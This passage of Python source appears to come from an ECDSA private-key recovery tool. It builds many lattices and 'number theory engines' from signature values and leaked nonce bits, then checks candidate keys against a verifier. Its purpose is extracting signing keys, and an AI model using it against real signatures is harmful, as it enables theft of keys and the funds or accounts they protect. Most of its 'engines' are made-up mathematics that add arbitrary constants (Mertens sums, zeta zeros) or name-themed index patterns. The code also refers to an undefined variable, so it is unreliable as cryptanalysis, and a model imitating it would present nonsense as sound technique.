        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            weight = weights[(i - 1) % len(weights)]
            twist = (i + weight * 2) % (dim - 1) + 1
            if twist < dim and twist != i:
                M[i, twist] = int(delta_z * scale)
        return M

    @staticmethod
    def build_derived_category_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            shift = (i + 1) % (dim - 1) + 1
            if shift < dim and shift != i:
                M[i, shift] = int(delta_z * scale)
            cone = (i * 2) % (dim - 1) + 1
            if cone < dim and cone != i and cone != shift:
                M[i, cone] = int(delta_r * scale)
        return M

    @staticmethod
    def build_perverse_sheaf_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        strata = [dim // 4, dim // 2, 3 * dim // 4]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            stratum = min(strata, key=lambda s: abs(s - i))
            if stratum > 0 and stratum < dim and stratum != i:
                M[i, stratum] = int(delta_z * scale)
        return M

    @staticmethod
    def build_intersection_cohomology_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        singularities = [dim // 3, 2 * dim // 3]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for sing in singularities:
                if abs(i - sing) < dim // 10 and sing > 0 and sing < dim and sing != i:
                    M[i, sing] = int(delta_z * scale)
        return M

    @staticmethod
    def build_hodge_theory_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        hodge_numbers = [(0, 0), (1, 0), (0, 1), (1, 1), (2, 0), (0, 2)]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            p, q = hodge_numbers[(i - 1) % len(hodge_numbers)]
            dolbeault = ((p + q) * i) % (dim - 1) + 1
            if dolbeault < dim and dolbeault != i:
                M[i, dolbeault] = int(delta_z * scale)
        return M

class FinalNumberTheoryEngines:
    @staticmethod
    def mertens_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def mertens(n):
            import math
            result = 0
            for k in range(1, n + 1):
                mobius = 1
                temp = k
                p = 2
                while p * p <= temp:
                    if temp % p == 0:
                        temp //= p
                        if temp % p == 0:
                            mobius = 0
                            break
                        mobius *= -1
                    p += 1
                if temp > 1:
                    mobius *= -1
                result += mobius
            return result
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        m = mertens(100)
        candidates = [(d_approx + m) % N_val, m % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def chebyshev_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        theta = 0
        for p in [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71, 73, 79, 83, 89, 97]:
            theta += math.log(p)
        psi = theta
        for k in range(2, 5):
            for p in [2, 3, 5, 7, 11, 13, 17, 19, 23]:
                if p ** k <= 100:
                    psi += math.log(p)
        candidates = [(d_approx + int(theta)) % N_val, (d_approx + int(psi)) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def von_mangoldt_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        von_sum = 0
        for n in range(2, 100):
            is_prime = all(n % p != 0 for p in range(2, int(n ** 0.5) + 1))
            if is_prime and n > 1:
                for k in range(1, 10):
                    if n ** k <= 100:
                        von_sum += math.log(n)
        candidates = [(d_approx + int(von_sum)) % N_val, int(von_sum) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def liouville_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def liouville(n):
            count = 0
            d = 2
            while d * d <= n:
                while n % d == 0:
                    count += 1
                    n //= d
                d += 1
            if n > 1:
                count += 1
            return (-1) ** count
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        L_sum = sum(liouville(n) for n in range(1, 100))
        candidates = [(d_approx + L_sum) % N_val, L_sum % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def prime_number_theorem_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        x = 100
        pi_x = sum(1 for n in range(2, x + 1) if all(n % p != 0 for p in range(2, int(n ** 0.5) + 1)))
        li_x = 0
        for n in range(2, x + 1):
            li_x += 1.0 / math.log(n)
        candidates = [(d_approx + pi_x) % N_val, (d_approx + int(li_x)) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def riemann_hypothesis_numerical_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        zeta_zeros = [14.1347, 21.0220, 25.0109, 30.4249, 32.9351, 37.5862, 40.9187, 43.3271, 48.0052, 49.7738]
        zero_sum = sum(int(z) for z in zeta_zeros)
        candidates = [(d_approx + zero_sum) % N_val, zero_sum % N_val]
        for zero in zeta_zeros[:5]:
            candidates.append((d_approx + int(zero * 1000)) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def dirichlet_character_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        L_sum = 0
        for q in [3, 4, 5, 7]:
            for a in range(1, q):
                if math.gcd(a, q) == 1:
                    chi = 1 if a % 2 == 1 else 0
                    for n in range(1, 50):
                        if math.gcd(n, q) == 1:
                            L_sum += chi * pow(n, -1, N_val) if math.gcd(n, N_val) == 1 else 0
        candidates = [(d_approx + L_sum) % N_val, L_sum % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def hadamard_product_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        product = 1
        for p in [2, 3, 5, 7, 11, 13]:
            factor = (1 - p ** -2) if p > 1 else 1
            product = (product * int(factor * 1000)) % N_val
        candidates = [(d_approx + product) % N_val, product]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def eulers_totient_sum_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def totient(n):
            result = n
            p = 2
            while p * p <= n:
                if n % p == 0:
                    while n % p == 0:
                        n //= p
                    result -= result // p
                p += 1
            if n > 1:
                result -= result // n
            return result
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        tot_sum = sum(totient(n) for n in range(1, 100))
        candidates = [(d_approx + tot_sum) % N_val, tot_sum % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def divisor_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def sigma_k(n, k):
            return sum(d ** k for d in range(1, n + 1) if n % d == 0)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        sigma_sum = sum(sigma_k(n, 1) + sigma_k(n, 2) for n in range(1, 50))
        candidates = [(d_approx + sigma_sum) % N_val, sigma_sum % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def ramanujan_sum_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def c_q(n, q):
            import math
            total = 0
            for a in range(1, q + 1):
                if math.gcd(a, q) == 1:
                    angle = 2 * math.pi * a * n / q
                    total += int(math.cos(angle) * 1000)
            return total // 1000
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        ramanujan_sum = sum(c_q(n, 12) for n in range(1, 20))
        candidates = [(d_approx + ramanujan_sum) % N_val, ramanujan_sum % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def farey_sequence_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        farey = [(0, 1), (1, 1)]
        for n in range(2, 20):
            new_farey = [farey[0]]
            for i in range(len(farey) - 1):
                a, b = farey[i]
                c, d = farey[i + 1]
                if b + d == n:
                    new_farey.append((a + c, b + d))
                new_farey.append(farey[i + 1])
            farey = new_farey
        mediant_sum = sum(a for a, b in farey) % N_val
        candidates = [(d_approx + mediant_sum) % N_val, mediant_sum]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def stern_brocot_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        def stern(n):
            if n == 0:
                return 0
            result = 1
            while n > 1:
                if n % 2 == 0:
                    result += 1
                n //= 2
            return result
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        stern_sum = sum(stern(n) for n in range(1, 100))
        candidates = [(d_approx + stern_sum) % N_val, stern_sum % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def continued_fraction_convergents_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        convergents = []
        for target in [d_approx / N_val, delta_z / N_val, delta_r / N_val]:
            cf = []
            x = target
            for _ in range(20):
                a = int(x)
                cf.append(a)
                if abs(x - a) < 1e-15:
                    break
                x = 1.0 / (x - a)
            p_prev, p_curr = 0, 1
            q_prev, q_curr = 1, 0
            for a in cf[:10]:
                p_new = a * p_curr + p_prev
                q_new = a * q_curr + q_prev
                if q_new > 0:
                    if math.gcd(q_new, N_val) == 1:
                        convergents.append((p_new * pow(q_new, -1, N_val)) % N_val)
                    else:
                        convergents.append(0)
                p_prev, p_curr = p_curr, p_new
                q_prev, q_curr = q_curr, q_new
        candidates = [c for c in convergents if 0 < c < N_val]
        candidates.append(d_approx)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def best_rational_approximation_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        best_approx = d_approx
        best_error = N_val
        for q in range(1, 10000):
            p = round(d_approx * q / N_val) * N_val // q
            error = abs(p - d_approx)
            if error < best_error and p > 0 and p < N_val:
                best_error = error
                best_approx = p
        candidates = [best_approx, d_approx]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def diophantine_approximation_2d_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        Q = 1000
        M = IntegerMatrix(3, 3)
        M[0, 0] = 1
        M[0, 1] = int(d_approx * Q / N_val)
        M[0, 2] = int(delta_z * Q / N_val)
        M[1, 1] = Q
        M[2, 2] = Q
        LLL.reduction(M)
        q = abs(int(M[0, 0]))
        if q == 0:
            q = 1
        p1 = int(M[0, 1])
        candidates = []
        try:
            d = (p1 * pow(q, -1, N_val)) % N_val
            candidates.append(d)
        except Exception:
            pass
        candidates.append(d_approx)
        return list(set(c for c in candidates if 0 < c < N_val))

class FinalUniversalSolver:
    ALL_MATH_ENGINES = [
        FinalMathematicalEngines.dedekind_eta_approach,
        FinalMathematicalEngines.modular_j_invariant_approach,
        FinalMathematicalEngines.ramanujan_tau_approach,
        FinalMathematicalEngines.sieve_methods_ecdsa,
        FinalMathematicalEngines.mobius_inversion_ecdsa,
        FinalMathematicalEngines.dirichlet_convolution_ecdsa,
        FinalMathematicalEngines.legendre_symbol_sum_ecdsa,
        FinalMathematicalEngines.jacobi_symbol_sum_ecdsa,
        FinalMathematicalEngines.kronecker_symbol_sum_ecdsa,
        FinalMathematicalEngines.gauss_sum_ecdsa,
        FinalMathematicalEngines.kloosterman_sum_ecdsa,
        FinalMathematicalEngines.salie_sum_ecdsa,
        FinalNumberTheoryEngines.mertens_function_approach,
        FinalNumberTheoryEngines.chebyshev_function_approach,
        FinalNumberTheoryEngines.von_mangoldt_approach,
        FinalNumberTheoryEngines.liouville_function_approach,
        FinalNumberTheoryEngines.prime_number_theorem_approach,
        FinalNumberTheoryEngines.riemann_hypothesis_numerical_approach,
        FinalNumberTheoryEngines.dirichlet_character_approach,
        FinalNumberTheoryEngines.hadamard_product_approach,
        FinalNumberTheoryEngines.eulers_totient_sum_approach,
        FinalNumberTheoryEngines.divisor_function_approach,
        FinalNumberTheoryEngines.ramanujan_sum_function_approach,
        FinalNumberTheoryEngines.farey_sequence_approach,
        FinalNumberTheoryEngines.stern_brocot_approach,
        FinalNumberTheoryEngines.continued_fraction_convergents_approach,
        FinalNumberTheoryEngines.best_rational_approximation_approach,
        FinalNumberTheoryEngines.diophantine_approximation_2d_approach,
        AdvancedInterpolationEngine.lagrange_interpolation_ecdsa,
        AdvancedInterpolationEngine.newton_interpolation_ecdsa,
        AdvancedInterpolationEngine.spline_interpolation_ecdsa,
        AdvancedInterpolationEngine.chebyshev_interpolation_ecdsa,
        AdvancedInterpolationEngine.hermite_interpolation_ecdsa,
        AdvancedExtrapolationEngine.richardson_extrapolation_ecdsa,
        AdvancedExtrapolationEngine.aitken_extrapolation_ecdsa,
        AdvancedExtrapolationEngine.shanks_transformation_ecdsa,
        AdvancedExtrapolationEngine.epsilon_algorithm_ecdsa,
        NevilleInterpolationEngine.neville_interpolation_ecdsa,
        NevilleInterpolationEngine.divided_differences_ecdsa,
        RombergIntegrationEngine.romberg_integration_ecdsa,
        RombergIntegrationEngine.adaptive_integration_ecdsa,
        PadicAnalysisEngine.padic_expansion_extended,
        PadicAnalysisEngine.padic_logarithm_approach,
        PadicAnalysisEngine.padic_exponential_approach,
        PadicAnalysisEngine.adele_ring_approach,
        ClassFieldTheoryEngine.ray_class_group_approach,
        ClassFieldTheoryEngine.idele_group_approach,
        IwasawaTheoryEngine.zeta_p_function_approach,
        IwasawaTheoryEngine.p_adic_l_function_approach,
        IwasawaTheoryEngine.cyclotomic_zeta_approach,
        EtaleCohomologyEngine.frobenius_trace_approach,
        EtaleCohomologyEngine.lefschetz_trace_approach,
        EtaleCohomologyEngine.weil_conjecture_approach,
        EtaleCohomologyEngine.etale_fundamental_group_approach,
        MotivicIntegrationEngine.motivic_measure_approach,
        MotivicIntegrationEngine.poincare_series_motivic,
        BerkovichSpaceEngine.berkovich_analytification,
        BerkovichSpaceEngine.tropicalization_approach,
        PerfectoidSpaceEngine.tilting_equivalence,
        PerfectoidSpaceEngine.prismatic_cohomology_approach,
        DerivedAlgebraicGeometryEngine.derived_intersection_approach,
        DerivedAlgebraicGeometryEngine.cotangent_complex_approach,
        DerivedAlgebraicGeometryEngine.derived_deformation_approach,
        HigherCategoryTheoryEngine.infinity_category_approach,
        HigherCategoryTheoryEngine.stable_infinity_category_approach,
        HigherCategoryTheoryEngine.spectrum_approach,
        HomotopyTypeTheoryEngine.univalence_approach,
        HomotopyTypeTheoryEngine.h_level_approach,
        HomotopyTypeTheoryEngine.higher_inductive_type_approach,
        AdvancedKummerApproach.kummer_extension_search,
        AdvancedKummerApproach.cyclotomic_field_search,
        AdvancedKummerApproach.hilbert_class_field_approach,
        AdvancedGaloisTheory.galois_orbit_search,
        AdvancedGaloisTheory.fixed_field_approach,
        ArithmeticGeometryEngine.elliptic_curve_analogy,
        ArithmeticGeometryEngine.tate_module_approach,
        ArithmeticGeometryEngine.weil_pairing_analogy,
        ArithmeticGeometryEngine.hasse_principle_search,
        ArithmeticGeometryEngine.poincare_series_search,
        ArithmeticGeometryEngine.zeta_function_approach,
        NumberTheoreticTransformEngine.convolution_ecdsa,
        CRTSolverEngine.crt_solve_ecdsa,
        CRTSolverEngine.crt_with_lattice,
        PolynomialSystemSolver.groebner_style_ecdsa,
        PolynomialSystemSolver.resultant_style_ecdsa,
        SubfieldAnalysisEngine.subfield_decomposition_ecdsa,
        DifferentialAnalysisEngine.differential_cryptanalysis_ecdsa,
        DifferentialAnalysisEngine.integral_cryptanalysis_ecdsa,
        DifferentialAnalysisEngine.higher_order_differential,
        IntegralApproachEngine.riemann_sum_approach,
        IntegralApproachEngine.monte_carlo_integral,
        IntegralApproachEngine.trapezoidal_rule_approach,
        IntegralApproachEngine.simpson_rule_approach,
        GeneratingFunctionEngine.generating_function_approach,
        GeneratingFunctionEngine.exponential_generating_function,
        GeneratingFunctionEngine.partition_function_approach,
        CodingTheoryEngine.reed_solomon_hint,
        CodingTheoryEngine.bch_code_hint,
        CodingTheoryEngine.convolutional_code_hint,
        ExtendedDiophantineSolver.best_approximation_ecdsa,
    ]

    @staticmethod
    def solve_all_engines(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        import time
        start = time.time()
        all_candidates = set()
        for engine in FinalUniversalSolver.ALL_MATH_ENGINES:
            if time.time() - start > 300:
                break
            try:
                result = engine(s1, s2, z1, z2, r1, r2, N_val, mask, known_val)
                if isinstance(result, list):
                    for d in result:
                        if isinstance(d, int) and 0 < d < N_val:
                            all_candidates.add(d)
                elif isinstance(result, int) and 0 < result < N_val:
                    all_candidates.add(result)
            except Exception:
                continue
        for d in sorted(all_candidates):
            try:
                if verifier.check_key(d, sig=cluster[0], full_k=None):
                    return d
            except Exception:
                continue
        return None

    @staticmethod
    def solve_all_searches(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        import time
        start = time.time()
        for search in UniversalSearchEngine.ALL_SEARCHES:
            if time.time() - start > 300:
                break
            try:
                result = search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster)
                if result and verifier.check_key(result, sig=cluster[0], full_k=None):
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def solve_all_lattices_comprehensive(solver, cluster, mask, known_val):
        import time
        start = time.time()
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        dims = [30, 40, 50, 60, 80, 100, 124, 150, 200]
        all_constructors = UniversalLatticeBuilder.ALL_CONSTRUCTORS + [
            FinalAdvancedLatticeConstructors.build_symmetric_group_lattice,
            FinalAdvancedLatticeConstructors.build_alternating_group_lattice,
            FinalAdvancedLatticeConstructors.build_dihedral_group_lattice,
            FinalAdvancedLatticeConstructors.build_cyclic_group_lattice,
            FinalAdvancedLatticeConstructors.build_lie_algebra_lattice,
            FinalAdvancedLatticeConstructors.build_root_system_lattice,
            FinalAdvancedLatticeConstructors.build_coxeter_group_lattice,
            FinalAdvancedLatticeConstructors.build_weyl_group_lattice,
            FinalAdvancedLatticeConstructors.build_braid_group_lattice,
            FinalAdvancedLatticeConstructors.build_knot_theory_lattice,
            FinalAdvancedLatticeConstructors.build_temperley_lieb_lattice,
            FinalComprehensiveEngines.build_torus_lattice,
            FinalComprehensiveEngines.build_sphere_lattice,
            FinalComprehensiveEngines.build_projective_space_lattice,
            FinalComprehensiveEngines.build_grassmannian_lattice,
            FinalComprehensiveEngines.build_flag_variety_lattice,
            FinalComprehensiveEngines.build_schubert_variety_lattice,
            FinalComprehensiveEngines.build_cohomology_ring_lattice,
            FinalComprehensiveEngines.build_chow_ring_lattice,
            FinalComprehensiveEngines.build_k_theory_lattice,
            FinalComprehensiveEngines.build_motivic_cohomology_lattice,
            FinalComprehensiveEngines.build_derived_category_lattice,
            FinalComprehensiveEngines.build_perverse_sheaf_lattice,
            FinalComprehensiveEngines.build_intersection_cohomology_lattice,
            FinalComprehensiveEngines.build_hodge_theory_lattice,
        ]
        for dim in dims:
            if time.time() - start > 300:
                break
            for constructor in all_constructors:
                if time.time() - start > 300:
                    break
                try:
                    M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                    M = LatticePreconditioner.full_precondition(M, dim, bound)
                    LLL.reduction(M)
                    for i in range(min(dim, 30)):
                        for j in range(min(dim, 15)):
                            d_cand = abs(int(M[i, j])) % N
                            if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
                except Exception:
                    continue
        return None

    @staticmethod
    def final_universal_solve(solver, cluster, mask, known_val):
        import time
        start = time.time()
        s1, s2 = cluster
        for kv in [known_val, (-known_val) % N]:
            result = FinalUniversalSolver.solve_all_engines(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, solver.verifier, cluster
            )
            if result:
                return result
            if time.time() - start > 600:
                break
            result = FinalUniversalSolver.solve_all_searches(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, solver.verifier, cluster
            )
            if result:
                return result
            if time.time() - start > 600:
                break
        result = FinalUniversalSolver.solve_all_lattices_comprehensive(solver, cluster, mask, known_val)
        if result:
            return result
        return None

class AdditionalComprehensiveEngines:
    @staticmethod
    def build_stiefel_variety_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n = dim - 1
        k = min(n // 2, 10)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            frame_idx = (i - 1) % n
            ortho_idx = (i - 1 + k) % n + 1
            if ortho_idx < dim and ortho_idx != i:
                M[i, ortho_idx] = int(delta_z * scale)
        return M

    @staticmethod
    def build_orbifold_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            quotient = (i * 3) % (dim - 1) + 1
            if quotient < dim and quotient != i:
                M[i, quotient] = int(delta_z * scale)
        return M

    @staticmethod
    def build_stacks_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            inertia = (i * i) % (dim - 1) + 1
            if inertia < dim and inertia != i:
                M[i, inertia] = int(delta_z * scale)
        return M

    @staticmethod
    def build_derived_stacks_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            cotangent = (i + (i * i) % dim) % (dim - 1) + 1
            if cotangent < dim and cotangent != i:
                M[i, cotangent] = int(delta_z * scale)
        return M

    @staticmethod
    def build_spectral_sequence_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for p in range(1, min(dim, 10)):
            for q in range(1, min(dim // 10, 10)):
                i = p + q * 10
                if i < dim:
                    M[i, 0] = int(delta_r * scale)
                    M[i, i] = int(bound)
                    differential = (i + 1) % (dim - 1) + 1
                    if differential < dim and differential != i:
                        M[i, differential] = int(delta_z * scale)
        return M

    @staticmethod
    def build_homotopy_groups_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        stable_range = min(dim // 2, 20)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i <= stable_range:
                suspension = (i * 2) % (dim - 1) + 1
                if suspension < dim and suspension != i:
                    M[i, suspension] = int(delta_z * scale)
        return M

    @staticmethod
    def build_cobordism_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            manifold = (i * 4) % (dim - 1) + 1
            if manifold < dim and manifold != i:
                M[i, manifold] = int(delta_z * scale)
        return M

    @staticmethod
    def build_k_theory_spectrum_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            bott = (i * 2) % (dim - 1) + 1
            if bott < dim and bott != i:
                M[i, bott] = int(delta_z * scale)
        return M

    @staticmethod
    def build_tmf_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            modular = (i * 24) % (dim - 1) + 1
            if modular < dim and modular != i:
                M[i, modular] = int(delta_z * scale)
        return M

    @staticmethod
    def build_string_structure_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            witten = (i * 2) % (dim - 1) + 1
            if witten < dim and witten != i:
                M[i, witten] = int(delta_z * scale)
        return M

    @staticmethod
    def build_elliptic_cohomology_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            formal_group = (i * i) % (dim - 1) + 1
            if formal_group < dim and formal_group != i:
                M[i, formal_group] = int(delta_z * scale)
        return M

    @staticmethod
    def build_chromatic_homotopy_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            morava = (i * pow(2, i % 5 + 1, N_val)) % (dim - 1) + 1
            if morava < dim and morava != i:
                M[i, morava] = int(delta_z * scale)
        return M

    @staticmethod
    def build_equivariant_homotopy_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
